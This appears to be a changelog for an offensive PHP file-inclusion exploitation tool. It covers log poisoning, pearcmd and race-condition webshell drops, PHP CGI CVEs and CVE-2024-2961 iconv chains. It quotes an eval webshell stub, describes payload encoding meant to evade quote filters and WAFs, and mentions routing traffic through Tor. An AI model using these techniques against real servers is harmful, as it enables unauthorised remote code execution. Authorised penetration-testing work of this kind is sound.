### 2026/12/24 - v3.0#beta.20

#### New Features
* **Log poisoning os-shell for file-inclusion techniques (AP/RP/ST)**: when only file-inclusion techniques (absolute path, relative path, path truncation) are detected and no direct RCE technique is available, the os-shell now automatically attempts log poisoning as a fallback. Injects PHP code into server log files via crafted HTTP requests, then includes the poisoned log via LFI to achieve remote code execution. Supports multiple poisoning vectors in prioritized phases:
  - **Phase 1 — Web server access/error logs**: Apache, Nginx, IIS, LiteSpeed, Lighttpd. Auto-detects the web server from HTTP response headers and tries its logs first. Covers both Linux and Windows log paths (e.g. `/var/log/apache2/access.log`, `C:/xampp/apache/logs/access.log`). IIS log paths include date-based rotation (`u_exYYMMDD.log`).
  - **Phase 2 — PHP error log / session poisoning**: tries `php_errors.log` and PHP session files (`sess_{SESSID}`).
  - **Phase 3 — `/proc/self/environ` and `/proc/self/fd`**: Linux-only. Brute-forces file descriptors in configurable range (`--fd-range`, default 0-15).
  - **Phase 4 — System service logs**: SSH auth log, FTP log, mail log, Samba log. Each service's port is tested for reachability before attempting poisoning. Configurable via `--ssh-port`, `--ftp-port`, `--smtp-port`, `--smb-port`.

  New CLI parameters:
  - `--poison-service` — target a specific service (apache, nginx, iis, litespeed, lighttpd, ssh, ftp, mail, smb, all)
  - `--log-path` — custom log file path (requires `--poison-service`)
  - `--ssh-port`, `--ftp-port`, `--smtp-port`, `--smb-port` — service port overrides
  - `--fd-range` — `/proc/self/fd` brute-force range (default: 0-15)

#### Refactoring
* **Converted all os-shell handlers to eval stub pattern**: all RCE handlers now use `<?php eval($_POST[N]);?>` (N = 6-digit random integer) instead of inline PHP code. The eval stub separates the injection vector from the execution payload — the stub is injected once, and all subsequent commands are sent via POST with two randomly-keyed parameters: one carrying `chr()`-encoded PHP execution code, the other carrying the hex-encoded shell command via `hex2bin()`. This eliminates all single and double quotes from PHP payloads using `chr()` encoding, making payloads immune to quote filtering/escaping.

* **Pearcmd config-create uses `<?=` short echo tag for URL payloads**: since the eval stub goes directly into the URL query string for pearcmd config-create, `<?php eval(...)?>` causes Apache 400 Bad Request due to the space between `<?php` and `eval`. Only pearcmd config-create now uses `<?=eval(...)?>` (no space needed); all other handlers retain the standard `<?php eval(...)?>` tag for maximum compatibility.

#### Bug Fixes
* **Fixed log poisoning baseline detection false positives/negatives**: PHP `include()` echoes the requested path multiple times in error messages (e.g. twice: once in `include(PATH)` and once in `Failed opening 'PATH'`). The baseline calibration assumed echo_factor=1, causing incorrect body size calculations. Now auto-detects the echo factor via `round(len_diff / path_diff)` and uses it for both baseline and per-file content size calculations. When echo_factor cannot be determined, baseline check is skipped entirely (set to -1) instead of using an incorrect value.

* **Fixed path truncation (ST) slash count not applied in os-shell**: `_lfi_path()` only handled relative path traversal (`../`) but not path truncation. ST findings store `move=0` and encode the slash count in `technique_type` (e.g. `path truncation (256 slashes)`). Added path truncation detection in `_lfi_path()` by checking `finding.technique_type.startswith('path truncation')`, extracting the slash count via regex, and applying `_pad_st_path()`.

* **Fixed debug/info messages showing absolute path instead of LFI path**: `_try_single_path()` in log poisoning and the success message both displayed the original absolute path (e.g. `C:/xampp/apache/logs/access.log`) even when using relative path traversal. Now shows the actual LFI path (e.g. `../../xampp/apache/logs/access.log`).

* **Simplified pearcmd/peclcmd path probing log output**: previously logged every individual path probe as a separate `[INFO]` message (60+ lines for Windows targets). Now displays one summary line per probing phase: "testing pearcmd/peclcmd.php via absolute path probing" for AP and "testing pearcmd/peclcmd.php via relative path probing (depth N-M)" for RP. Individual path probes are logged at `[DEBUG]` level. `--test-skip` uses the summary message for filtering.

---

### 2026/12/22 - v3.0#beta.19

#### Bug Fixes
* **Fixed lfi-shell not decoding base64 output for php://filter technique**: when using `php://filter/convert.base64-encode/resource=` in the interactive lfi-shell, the response was displayed as raw base64 instead of decoded plaintext. Now automatically detects when a base64 filter is active and decodes the output before display. Also applies to custom filters containing "base64".

* **Fixed lfi-shell not padding slashes for suffix truncation (ST) technique**: when using the path truncation technique in lfi-shell, file paths were sent without the repeated slashes that made the technique work during scanning. Now automatically pads slashes to match the total character count that succeeded during scanning, adjusting the slash count based on path length (shorter paths get more slashes, longer paths get fewer).

* **Fixed lfi-shell not supporting CGI techniques (CVE-2012-1823 / CVE-2024-4577)**: when only CGI argument injection was detected, lfi-shell failed with "Could not locate injection point" because CGI techniques bypass normal parameter injection. Now provides a dedicated CGI shell that reconstructs the full exploit URL (`auto_prepend_file`/`auto_append_file`) with the user's file path, preserving the scan's soft hyphen prefix, CGI path, and include directive.

---

### 2026/12/22 - v3.0#beta.18

#### New Features
* **Network proxy support (`--proxy`, `--proxy-cred`, `--proxy-file`)**: route all outgoing traffic through HTTP, SOCKS4 or SOCKS5 proxies. Supports proxy authentication (username:password) and round-robin rotation from a proxy list file. All request paths are covered — scan requests, lfi-shell, os-shell race conditions, session uploads and phpinfo races all go through the configured proxy.

* **Tor anonymity network support (`--tor`, `--tor-port`, `--tor-type`, `--check-tor`)**: automatically route traffic through the Tor network (default: SOCKS5 on 127.0.0.1:9050). `--check-tor` verifies the Tor connection is working via check.torproject.org. Supports SOCKS4, SOCKS5 and HTTP proxy types for Tor.

* **Custom temp directory (`--tmp-dir`)**: override the temp directory used by race condition (RC) and session upload (SUP) techniques for webshell placement (e.g. `--tmp-dir /tmp` or `--tmp-dir C:/xampp/tmp`).

* **Connection failure prompt**: after all retry attempts are exhausted, the tool now asks: "there seems to be a continuous problem with connection to the target. Are you sure that you want to continue? [y/N]". Defaults to N in `--batch` mode.

#### Changes
* **Default retry count changed from 3 to 5**: `--retries` now defaults to 5 for better resilience against transient connection issues.

* **Auto-increase timeout to 30 seconds when using proxy**: when `--proxy`, `--proxy-file` or `--tor` is specified and `--timeout` is not explicitly set, the default timeout is automatically increased from 5 to 30 seconds to accommodate proxy latency and tools like Burp Suite Intercept.

#### Bug Fixes
* **Fixed phpinfo race condition failing on low-latency networks**: increased `HEADER_PADDING` from 4000 to 8000 to ensure the phpinfo response (~314KB) exceeds the Linux kernel's default TCP send buffer (~208KB). With the smaller padding (~198KB response), PHP could write the entire output into the kernel buffer and exit immediately, cleaning up the temp file before any LFI request could reach it. The larger padding forces the server to block while sending, keeping PHP alive and the temp file on disk.

* **Fixed phpinfo os-shell using 6 `../` instead of 3**: `_detect_tmp_dir()` extracted the directory from the finding payload including the `../` prefix (e.g. `../../../tmp` instead of `/tmp`), causing `_lfi_path()` to add another 3 `../` on top, resulting in 6 total. Fixed to strip the traversal prefix and return an absolute path.

* **Fixed RC Windows finding payload showing absolute path instead of relative path**: when relative path (RP) was detected but not absolute path (AP), the race condition's Windows scan stored the raw absolute path (e.g. `C:/xampp/tmp/phpXXXX.tmp`) as the finding payload instead of converting it to relative form (e.g. `../../xampp/tmp/phpXXXX.tmp`).

* **Fixed RC/SUP INFO messages always showing absolute path**: the "trying temp directory" and "trying session directory" INFO messages always displayed the absolute path from phpinfo, even when only relative path traversal was detected. Now follows the AP/RP detection result for consistent display.

* **Fixed slash direction inconsistency between RC and SUP**: RC displayed forward slashes (`C:/xampp/tmp`) while SUP displayed backslashes (`C:\xampp\tmp`) for the same path. SUP now normalizes backslashes from phpinfo's `session.save_path` to forward slashes.

* **Fixed `--tmp-dir` not working in SUP scanning phase**: `--tmp-dir` was only applied in the os-shell phase but not in the session upload progress scanning phase. Now `config.tmp_dir` takes priority over phpinfo-detected and default session directories during scanning.

* **Fixed HTTP proxy timeout with Burp Suite**: `_http_connect()` used the CONNECT method for all HTTP proxy targets. Burp Suite responds to CONNECT by initiating a TLS handshake, but plain HTTP targets send no TLS ClientHello — both sides hang until timeout. Added `_ProxyRelay` transparent wrapper class and `target_is_ssl` parameter: HTTP proxy + HTTP target now uses relay mode (full URL in request line, e.g. `GET http://host/path`), while HTTP proxy + HTTPS target uses CONNECT tunnel as before.

#### Internal
* **Pure Python SOCKS4/SOCKS5/HTTP proxy implementation**: implemented in `lib/connection.py` with no external dependencies (no PySocks or requests). Supports SOCKS4, SOCKS5 (CONNECT tunnel), and HTTP proxy (CONNECT tunnel for HTTPS, relay mode for HTTP). Uses `create_socket()` as the single entry point for all proxy-aware TCP connections across the entire codebase.

* **`_ProxyRelay` transparent socket wrapper**: for HTTP proxy relay mode, intercepts `sendall()`/`send()` to rewrite the HTTP request line from relative (`GET /path`) to absolute (`GET http://host:port/path`) and inject `Proxy-Authorization` header when credentials are configured. All other socket methods are delegated transparently via `__getattr__`.

---

### 2026/12/17 - v3.0#beta.17

#### Refactoring
* **Split `os_shell.py` into `lib/os_shell/` package**: the monolithic `os_shell.py` (2933 lines) has been split into 8 focused modules for better maintainability:
  - `base.py` — `BaseRceHandler` base class
  - `handlers.py` — `ExpectHandler`, `PhpInputHandler`, `CgiHandler`, `DataWrapperHandler`
  - `pearcmd_handler.py` — `PearcmdHandler`
  - `session_handler.py` — `SessionNoCleanupHandler`, `SessionRaceHandler`
  - `phpinfo_handler.py` — `PhpinfoRaceHandler`
  - `filter_handler.py` — `PhpFilterHandler`
  - `cve_2024_2961.py` — `Cve2024_2961Handler` and ELF/heap helper functions

* **Created `lib/connection.py` connection abstraction**: centralized `SSL_CONTEXT` and `create_connection()` as the single entry point for all outgoing TCP connections. This prepares the codebase for future proxy/SOCKS/Tor support — only this module needs modification to route all traffic through a proxy.

* **Extracted shared phpinfo helpers into `lib/phpinfo_utils.py`**: `fetch_phpinfo()` and `extract_phpinfo_value()` were duplicated between `race_condition.py` and `session_upload.py` (~60 lines each). Now shared from a single module.

#### Bug Fixes
* **Fixed `Content-Length` calculation in HTTP client**: `http_client.py` used `len(post_body)` which counts characters instead of bytes. For non-ASCII POST data, this produced an incorrect `Content-Length` header. Fixed to use `len(post_body.encode())`.

* **Fixed relative path resolution across modules**: `http_client.py`, `payloads.py`, `session.py`, and `config.py` used relative paths (`./data/...`, `./tamper`, `.saves`) which broke when the tool was executed from a directory other than the project root. All paths now resolve relative to the project's installation directory using `__file__`-based resolution.

* **Fixed phpinfo race os-shell on Windows (XAMPP/WAMP)**: the phpinfo race handler only tried `C:/Windows/Temp` as the webshell directory, which is typically not writable by the XAMPP/WAMP Apache process. Now dynamically detects the PHP temp directory from the race condition finding payload (e.g., `C:/xampp/tmp`) and tries it first. Also added `C:/xampp/tmp`, `C:/wamp/tmp`, `C:/wamp64/tmp` to the fallback list. Same fix applied to session upload race handler.

* **Fixed Windows drive-letter path handling in PEAR technique**: `pearcmd.py` prepended `../` traversal to Windows drive-letter paths (e.g., `../../C:/xampp/php/pear/pearcmd.php`) instead of stripping the drive letter first. Also fixed: when `found_absolute` is True, the technique now starts scanning from depth 0 (absolute paths) instead of skipping directly to the found traversal depth.

* **Fixed Windows drive-letter path handling in suffix truncation technique**: `suffix_truncation.py` dropped traversal entirely for Windows drive-letter paths instead of stripping the drive letter and applying traversal correctly.

* **Fixed Windows drive-letter path handling in lfi-shell**: the interactive lfi-shell now strips drive letters from Windows absolute paths when using relative path traversal, preventing malformed payloads like `../../C:/Windows/win.ini`.

* **Fixed session race handler reusing stale session ID across shell directories**: `SessionRaceHandler` generated a single session ID in `__init__` and reused it across all `shell_dir` iterations. When the first directory (e.g. `C:/Windows/Temp`) failed, the session file still contained the old dropper code pointing to that directory, so subsequent attempts to write to other directories (e.g. `C:/xampp/tmp`) re-executed the stale dropper instead of the new one. Now regenerates the session ID before each `_race_to_include` call. (Pre-existing bug, not introduced by refactoring.)

* **Fixed session race handler shell directory priority**: `SessionRaceHandler` tried `C:/Windows/Temp` first even when the session save path (`session.save_path`) pointed elsewhere. Now always puts the detected session save path at the front of the directory list, since it's the most likely writable location.

* **Fixed class-level list mutation in session and phpinfo race handlers**: `shell_dirs = self.SHELL_DIRS_WINDOWS` assigned a reference to the class-level list, so `remove()`/`insert()` operations mutated the shared class variable across all instances. Fixed by using `list(self.SHELL_DIRS_WINDOWS)` to create a copy. (Pre-existing bug, not introduced by refactoring.)

* **Fixed php://filter scanner ignoring RP/AP detection for wrapper target**: `php_filter.py` always used absolute paths (`C:/windows/win.ini` or `/etc/passwd`) for the `resource=` parameter, even when only relative path (RP) traversal was detected. Now respects the detected inclusion technique: if AP exists, use AP; if only RP exists, convert the target to relative traversal (e.g. `../../windows/win.ini` or `../../../etc/passwd`).

---

### 2026/12/16 - v3.0#beta.16

#### New Features
* **Multi-function RCE fallback for os-shell**: when `passthru` is in `disable_functions`, the os-shell now automatically tries alternative PHP execution functions in order: `passthru > system > shell_exec > exec > popen > proc_open`. Each handler probes `ini_get('disable_functions')` to detect which functions are disabled, then iterates through available functions until one succeeds.

* **`disable_functions` detection via `ini_get()`**: dynamic code handlers (php://input, CGI, data://) probe `ini_get('disable_functions')` before attempting RCE, allowing them to skip disabled functions without blind guessing.

* **Webshell-writing handlers try multiple function variants**: pearcmd, session upload progress (no-cleanup and race), phpinfo race, and CVE-2024-2961 handlers now write different webshell versions for each exec function, testing each one until a working function is found. Failed webshells are cleaned up automatically.

* **Added `popen` and `proc_open` support to php://filter handler**: `PhpFilterHandler.EXEC_FUNCS` expanded from 4 to 6 functions, and `_exec_with()` now uses the shared `_php_exec_code()` from the base class for consistent code generation across all handlers.

---

### 2026/12/15 - v3.0#beta.15

#### Improvements
* **Renamed `GOPHER` technique identifier to `GOP`**: the `--technique` and `--skip-technique` parameter now uses the shorter `GOP` identifier for the gopher:// wrapper detection technique (previously `GOPHER`).

* **Added `peclcmd.php` testing to `PEAR` technique**: `peclcmd.php` is functionally identical to `pearcmd.php` but may not be blocked by WAF rules targeting `pearcmd`. Added paths for both Linux (`/usr/local/lib/php/peclcmd.php`, `/usr/share/pear/peclcmd.php`) and Windows (`C:/xampp/php/pear/peclcmd.php`, etc.). Log messages now display the actual file being tested (`pearcmd.php` or `peclcmd.php`).

#### Bug Fixes
* **Fixed pearcmd os-shell traversal depth mismatch**: when pearcmd.php was found at a traversal depth (e.g. depth 5 via `../../../../../usr/local/lib/php/pearcmd.php`), the os-shell handler used the global `config.found_move` (which could be 0) instead of the finding's actual depth for constructing the webshell include path. This caused the webshell to be written successfully but the include path lacked the required traversal prefix (e.g. `/tmp/shell.php` instead of `../../../../../tmp/shell.php`), failing to establish the os-shell. Fixed by overriding `_lfi_path` in `PearcmdHandler` to use `finding.move`.

---

### 2026/12/15 - v3.0#beta.14

#### New Features
* **Added Windows keep-alive scan technique for phpinfo race condition (`RC`)**: on Windows, Apache mpm_winnt uses non-blocking overlapped I/O, making the Linux `SO_RCVBUF` backpressure technique ineffective (PHP output arrives as a single burst after execution completes). The new approach calibrates the current temp file hex value, sends flood phpinfo uploads to create CPU contention, then scans predicted hex names using keep-alive LFI sockets before the flood PHP processes finish — achieving ~22% per-attempt success rate on Windows targets.

* **Added `auto_append_file` fallback for PHP CGI techniques**: CVE-2012-1823 and CVE-2024-4577 now try `auto_append_file` as a fallback when `auto_prepend_file` is restricted, doubling the chance of successful exploitation. The os-shell `CgiHandler` also iterates both directives.

* **Added `found_absolute` tracking for absolute path injection**: when absolute path injection is detected, subsequent techniques (SUP, suffix truncation, os-shell) can use the absolute path directly without traversal prefixes, improving reliability on Windows targets where drive-letter paths were incorrectly prepended with `../`.

#### Improvements
* **Added `die;` to all webshell and dropper payloads**: all os-shell handlers (php://input, CGI, data://, session, phpinfo race, php://filter, CVE-2024-2961) now terminate execution with `die;` after output, preventing content after the shell output from interfering with response parsing.

* **Improved `SO_RCVBUF` application for Linux RC**: the phpinfo race now creates a raw socket and sets `SO_RCVBUF` before `connect()`, ensuring the small receive buffer is applied from the start of the connection (previously set after connect, which may not take effect on some systems).

* **LFI sockets now connected after `tmp_name` extraction (Linux RC)**: in `_phpinfo_race_attempt_rcvbuf`, LFI connections are created after successfully extracting `tmp_name` from the phpinfo response, avoiding wasted connections on calibration failures.

* **Session upload race always uses loop mode**: removed `fast_network` conditional branching — chunk delay is now always 0.02s, the 0.3s pre-fire delay is always applied, and LFI threads always loop, ensuring consistent behavior regardless of network latency.

* **Reordered Windows session directories**: `C:/xampp/tmp` is now tried before `C:/Windows/Temp` in the session upload progress technique, matching the more common XAMPP default configuration.

* **Added per-directory skip support for session upload progress**: each session directory test now has a descriptive message that can be filtered via `--test-skip`, allowing users to skip known non-writable directories.

* **Added padded HTTP headers for phpinfo upload**: 8 standard headers (Accept, Accept-Language, User-Agent, Pragma, Referer, Cache-Control, Accept-Charset, Accept-Encoding) are now padded to increase the phpinfo response size, widening the race window. Cookie and URL padding are applied only on Linux to avoid issues with Windows request size limits.

* **Displayed winning attempt number for os-shell**: the "os-shell established" message now shows the attempt number (e.g. "won on attempt 14") for race-based techniques, aiding in performance analysis.

* **RCE priority reordered**: `php://filter wrapper` (iconv chain) is now tried before session upload progress techniques in the os-shell handler, as iconv chain RCE is more reliable than race-based approaches.

* **Windows RC attempt limit warning**: when the target is Windows and `--rc-count` is ≤1000, a prompt now warns that more attempts may be needed and offers to increase the limit to 2000.

#### Bug Fixes
* **Fixed php://filter os-shell overwriting POST data**: `PhpFilterHandler.execute()` now merges the original POST data (e.g. `act=test1`) with the eval POST parameter instead of replacing it. Previously, `post_override` discarded the original POST data, causing targets that require specific POST parameters to trigger `include()` to fail silently.

* **Fixed Windows session upload progress os-shell failing**: backslash paths from phpinfo's `session.save_path` (e.g. `C:\xampp\tmp`) were embedded in PHP double-quoted strings, where `\x` is interpreted as a hex escape and `\t` as a tab character, causing `file_put_contents()` to write to an invalid path. All session handlers now normalize backslashes to forward slashes.

* **Fixed session upload progress payload displaying mixed slashes**: the detection output showed `C:\xampp\tmp/sess_xxx` with inconsistent separators. Session save paths from phpinfo are now normalized to forward slashes before constructing the payload path.

* **Fixed keep-alive LFI scan hanging on small responses**: the HTTP response boundary detection used `</html>` tag matching and `len(resp) > 500`, which failed for responses under 500 bytes without HTML closing tags (e.g. PHP include warnings at 358 bytes). Replaced with proper `Content-Length` header parsing to correctly delimit HTTP responses on keep-alive connections.

* **Fixed iconv chain missing `+` and `/` characters**: added iconv filter chain files for base64 characters `+` (0x2b) and `/` (0x2f), and added the missing `convert.iconv.utf-8.utf-7` filter step after each base64-decode/encode cycle. Previously, payloads containing these characters would fail silently.

* **Fixed iconv chain files missing trailing newlines**: all `data/iconv/` files now have proper trailing newlines, and `php_wrapper.py` applies `.strip()` when reading them to handle both formats.

* **Fixed iconv chain path resolution**: `php_wrapper.py` now resolves `data/iconv/` relative to its own `__file__` path instead of using `./data/iconv/`, which failed when the working directory was not the project root.

* **Fixed `_lfi_path` incorrectly handling Windows drive-letter paths**: the traversal logic in `BaseRceHandler._lfi_path()` now properly strips the drive-letter prefix (e.g. `C:/`) when applying traversal, instead of skipping traversal entirely for drive-letter paths.

* **Fixed cached findings not restoring `found_absolute`**: when loading findings from session cache (`--flush-session` not set), `found_absolute` was not restored, causing subsequent techniques to use unnecessary traversal prefixes. The main loop now restores both `found_absolute` and `found_move` from cached findings.

---

### 2026/12/12 - v3.0#beta.13

#### Bug Fixes
* **Fixed HTTP chunked transfer encoding not handled**: the raw socket HTTP client did not decode `Transfer-Encoding: chunked` responses. When accessing targets through reverse proxies (ngrok, CDN, etc.) that convert responses to chunked encoding, large response bodies (e.g. `/proc/self/maps` ~60KB) were split across multiple chunks with embedded chunk size markers, breaking base64 extraction and causing CVE-2024-2961 exploitation to fail with `/proc/self/maps not readable`.

---

### 2026/12/12 - v3.0#beta.12

#### Improvements
* **`--rc-count` default changed from 1000 to 500**: under normal network conditions, 500 attempts is usually sufficient for race condition exploitation.

* **Added warning messages for better user awareness**:
  - **RC/SUP**: before race condition tests, displays a warning about the current `--rc-count` limit and how to adjust it.
  - **RC**: when `--phpinfo` or `--phpinfo-req` is not set, now explicitly warns and explains why RC is skipped (previously skipped silently).
  - **php://filter**: when `--php-wrap` is not set, warns about the default test target(s) based on detected OS — `/etc/passwd` (Linux), `C:/windows/win.ini` (Windows), or both (unknown OS). The existing recommendation to use `--php-wrap` for better detection is now displayed alongside this warning instead of at startup.

* **pearcmd config-create self-cleanup**: the verification payload now includes `unlink(__FILE__)` so the test file is automatically deleted after inclusion, preventing leftover artifacts on the target.

---

### 2026/12/12 - v3.0#beta.11

#### New Features
* **Added `GOP` technique** for detecting `gopher://` wrapper support via out-of-band callback. Sends a valid HTTP GET request encoded inside the gopher URI (`gopher://host:port/_<url-encoded HTTP GET>`) so the HTTP-based OOB server can receive and validate it. Registered as an independent technique — can be tested via `--technique GOP` or skipped via `--skip-technique GOP`. Included in the default technique set.

* **Added `--suffix-ext` parameter** for targets where `include()` appends a forced file extension (e.g. `include($input . '.php')`). Each technique adapts accordingly:
  - **php://filter**: strips the extension from the resource target so include() re-appends it.
  - **RC / SUP**: skips automatically (temp/session files have no extension, so include() would append an incorrect one).
  - **PEAR**: strips the extension from pearcmd.php probe paths and shell include paths.
  - **os-shell handlers**: `SessionNoCleanupHandler`, `SessionRaceHandler`, `PhpinfoRaceHandler` skip when suffix_ext is set; `PearcmdHandler` and `_lfi_path()` strip the extension from shell paths.
  - **lfi-shell**: automatically strips the extension from user input paths.

* **Added `--php-wrap` parameter** (renamed from `--php-wrapper`) to specify the test file for `php://filter`. This is a separate concern from `--suffix-ext` — use `--php-wrap phpinfo` to test `php://filter/resource=phpinfo` even when `--suffix-ext .php` is active.

#### Bug Fixes
* **Fixed parameter injection not clearing original values**: when testing `file=test_file.txt` with payload `/etc/passwd`, the result was `file=test_file.txt/etc/passwd` instead of `file=/etc/passwd`. Both `_mark_param()` (query string) and `_mark_json_value()` (JSON body) now clear the original value before injecting the payload marker.

* **Fixed pearcmd.php suffix_ext handling**: pearcmd probe paths, config-create shell include paths, and install shell include paths now strip suffix_ext so include() re-appends it correctly (e.g. `pearcmd.php` → `pearcmd` → include appends `.php`).

---

### 2026/12/11 - v3.0#beta.10

#### New Features
* **Added `--skip-technique` parameter** to skip specified testing techniques (e.g. `--skip-technique AP,ST`). Mutually exclusive with `--technique` — use one or the other.

* **Added `--callback-timeout` parameter** to adjust the number of seconds to wait for RFI/SSRF/pearcmd out-of-band callbacks. Default: 5 seconds.

* **Path traversal depth sharing (`found_move`)**: when the relative path (RP) technique discovers a working traversal depth (e.g. `../../../`), all subsequent techniques automatically reuse it:
  - **RC** (race condition): prepends traversal to the temp file path in LFI requests.
  - **SUP** (session upload progress): prepends traversal to the session file path.
  - **ST** (suffix truncation): prepends traversal to null byte and long path truncation payloads.
  - **PEAR** (pearcmd.php): starts probing from the discovered depth; uses traversal for shell file inclusion.
  - **os-shell handlers** (pearcmd, session race, session no-cleanup, phpinfo race): all use `_lfi_path()` helper to prepend traversal to absolute paths for LFI inclusion.

#### Improvements
* **`--move` default changed from 5 to 8**, providing deeper traversal coverage by default.

* **Payload display now compresses long repeated characters**: path truncation payloads like 4096 slashes are displayed as `'/' * 4096 + etc/passwd` instead of printing thousands of characters.

* **Cached session now restores `found_move`**: previously, loading results from cache skipped the RP scan, leaving `found_move` at 0 — causing os-shell handlers to omit path traversal. Now `found_move` is restored from cached findings.

* **SUP adaptive race mode for low-latency networks**: SUP (session upload progress) and os-shell `SessionRaceHandler` now measure network RTT before starting the race. On fast networks (RTT < 10ms, e.g. direct Docker bridge), automatically switches to adaptive mode:
  - Upload socket uses `TCP_NODELAY` + `SO_SNDBUF=1024` to prevent TCP buffering.
  - Chunk delay increased from 5ms to 20ms to extend the upload window.
  - 300ms warmup delay after upload starts, ensuring the session file exists before LFI fires.
  - LFI workers loop continuously during the upload window instead of firing once and exiting.

#### Bug Fixes
* Fixed pearcmd.php not attempting path traversal when `include()` has a non-controllable prefix (e.g. `include('xxx/' . $_GET['lang'])`). Pearcmd now iterates traversal depths when probing for the pearcmd.php path.

* Fixed os-shell handlers (pearcmd, session race, phpinfo race) using absolute paths without traversal prefix — shell verification and command execution would fail when the target requires `../` traversal.

* Fixed os-shell cleanup (`rm -f`) using the LFI include path (with `../` prefix) instead of the actual filesystem path. Cleanup now uses the absolute path; LFI inclusion uses the traversal-prefixed path.

* Fixed double slashes in traversal paths (e.g. `../../..//tmp/xxx` → `../../../tmp/xxx`) by stripping leading `/` from absolute paths before prepending traversal.

* Fixed phpinfo race condition Finding payload missing traversal prefix (displayed `/tmp/phpXXX` instead of `../../../tmp/phpXXX`). The LFI request already included traversal, but the stored payload did not reflect it.

* Fixed `--path-depth` not initializing `found_move`, causing other techniques (RC, SUP, ST, os-shell) to ignore the user-specified depth when RP was skipped. Now `--path-depth N` sets `found_move = N` at startup so all techniques apply the traversal immediately.

* Fixed Windows absolute paths (e.g. `C:/Windows/win.ini`) incorrectly receiving `../` traversal prefix. Drive-letter paths are already absolute and should not be prepended with traversal. Affected suffix truncation (null byte and long path) and os-shell `_lfi_path()`.

---

### 2026/12/11 - v3.0#beta.09

#### New Features
* **Added `--phpinfo-req` parameter** to load a raw HTTP request file (Burp Suite style) for accessing phpinfo pages that require POST parameters or custom headers. When phpinfo is behind a custom endpoint (e.g. requiring `xxx=info` POST parameter to trigger), `--phpinfo-req xxx.req` replays the raw request with the necessary parameters merged into the race condition's multipart upload. Supports `--force-ssl` for protocol upgrade. Applied to RC technique, SUP technique (phpinfo settings detection), and `--os-shell` PhpinfoRaceHandler.

* **Added `--rc-count` parameter** (renamed from `--race-count`) to control the maximum number of race condition attempts for RC/SUP techniques. Default: 1000.

* **Added `SUP` as an independent technique identifier** for session upload progress LFI. Previously SUP was bundled with RC; now it can be tested independently via `--technique SUP` without requiring `--phpinfo`.

* **Added `--os-shell` support for phpinfo race condition** (`PhpinfoRaceHandler`): when the phpinfo race condition technique detects RCE, `--os-shell` can now exploit it by racing a dropper payload that writes a persistent webshell to disk (`/tmp`, `/dev/shm`, `/var/tmp`), then using that webshell for all subsequent commands.

#### Improvements
* **phpinfo race condition now works reliably against remote targets** (not just localhost). Key optimizations:
  - **Offset calibration**: a preliminary request finds the byte offset of `tmp_name` in the phpinfo response; subsequent attempts read exactly to that offset instead of scanning the entire response.
  - **Concurrent overloading**: 20 parallel phpinfo uploads (configurable via `RACE_CONCURRENCY`) put load on the server, slowing PHP output and widening the race window.
  - **Pre-connected LFI sockets**: TCP connections for LFI requests are established before the phpinfo upload begins, eliminating handshake latency from the race window.
  - **TCP back-pressure**: `SO_RCVBUF` set to 1024 bytes on the phpinfo socket shrinks the TCP window, causing the server to block when we stop reading — keeping PHP alive and the temp file intact.
  - **Reduced padding**: `HEADER_PADDING` reduced from 50000 to 4000, extra headers removed, keeping the `tmp_name` offset small (~152KB) so it can be found quickly.
  - **Reduced dummy files**: `DUMMY_FILES` reduced from 150 to 20 (PHP's `max_file_uploads` default is 20; excess files are silently dropped).

* **RC and SUP techniques now distinguish between `include()` and `file_get_contents()`**: the marker `<?php echo "MARKER"; ?>` contains the literal string "MARKER" even when read as plain text, causing false positive detection of code execution. Both techniques now check whether the full PHP tag appears in the response body — if it does, the target only reads files and does not execute PHP code. When read-only is detected, the race bails out early with a clear message: `"target reads file content but does not execute PHP code (file_get_contents, not include)"`.

* **SUP read-only detection now skips remaining session directories**: previously, after detecting read-only on `/tmp`, the tool continued racing all remaining session paths (`/var/lib/php/sessions`, etc.) which could take thousands of attempts. Now it immediately stops testing all directories once any path confirms the target is read-only.

* **`--os-shell` dropper race success message promoted to INFO level** for phpinfo race condition, so the "won on attempt N" message is visible without debug verbosity.

---

### 2026/12/10 - v3.0#beta.08

#### Improvements
* **pearcmd.php config-create payloads now use `<?=` short echo tags** instead of `<?php%0A`: PHP's `$_SERVER['argv']` in web mode does NOT URL-decode `%0A`, so `<?php%0Aecho` caused a syntax error when the config file was included. The `<?=` short tag needs no whitespace after the opening tag, solving this issue across all PHP versions (5.4+).

* **pearcmd.php POST detection now uses multi-probe commands** (`list-channels`, `list`, `config-show`): `help` outputs to stderr (empty response body), and a single probe command could be individually disabled. Multiple probes with universal keywords (`installed packages`, `registered channels`, `php_dir`, `bin_dir`) ensure reliable detection.

* **Callback IP selection now prefers non-gateway addresses**: IPs ending in `.1` (often virtual bridge/gateway IPs from VMware, VirtualBox, WSL) are deprioritized in the selection menu. When multiple non-gateway IPs are detected, a warning is shown.

* **RFI technique type labels shortened** from `remote file inclusion` to `RFI`, `RFI (no exec)`, `RFI (fetch only)`.

* **pearcmd os-shell now logs payload and debug output**: `_send_pearcmd` logs the actual HTTP payload (visible with `-v 3`), and `setup()` logs debug messages when config-create or webshell verification fails, making it possible to diagnose os-shell establishment failures.

#### Bug Fixes
* Fixed `get_local_ips()` on Linux/Kali returning only `127.0.1.1` (from `/etc/hosts`): added `ip -4 addr` / `ifconfig` command parsing and `netifaces` support as primary methods, with `socket.getaddrinfo` as fallback. All `127.x.x.x` addresses are now filtered.

---

### 2026/12/10 - v3.0#beta.07

#### New Features
* Added `--direct-pwn` parameter to skip webshell upload phase and go straight to direct command execution mode (CVE-2024-2961). Useful when the web document root is unknown or unwritable.

* Added `--flush-current-session` parameter to flush only the session file for the current URL path and parameters, while keeping other sessions for the same domain intact.

* Added `--fresh-queries` parameter (sqlmap-compatible) to run a scan without loading or saving any session data.

#### Improvements
* **Session key now includes URL path and parameter names**: previously, session data was cached per domain only, so testing different parameters or paths on the same host would load stale cached results instead of re-scanning. Now each unique combination of domain + path + GET/POST parameter names gets its own session file. This matches sqlmap-style behavior where each injection target is tracked independently.

* **`--flush-session` now clears all sessions for the domain**, not just the current one. Use `--flush-current-session` for per-target-specific flush.

* **Three-tier eval iconv chain architecture** (CVE-2024-2961 `--os-shell`): the iconv chain now only carries the shortest possible PHP code `<?php eval($_POST[N]);?>` (N = random 100–999). Exec logic, output markers, and the actual command are all sent via POST — two randomly-keyed parameters per request:
  - `POST[N]` = PHP code with `chr()`-based output markers (completely quote-free, immune to `magic_quotes`)
  - `POST[M]` = hex-encoded shell command (M = random 100–999, different from N)

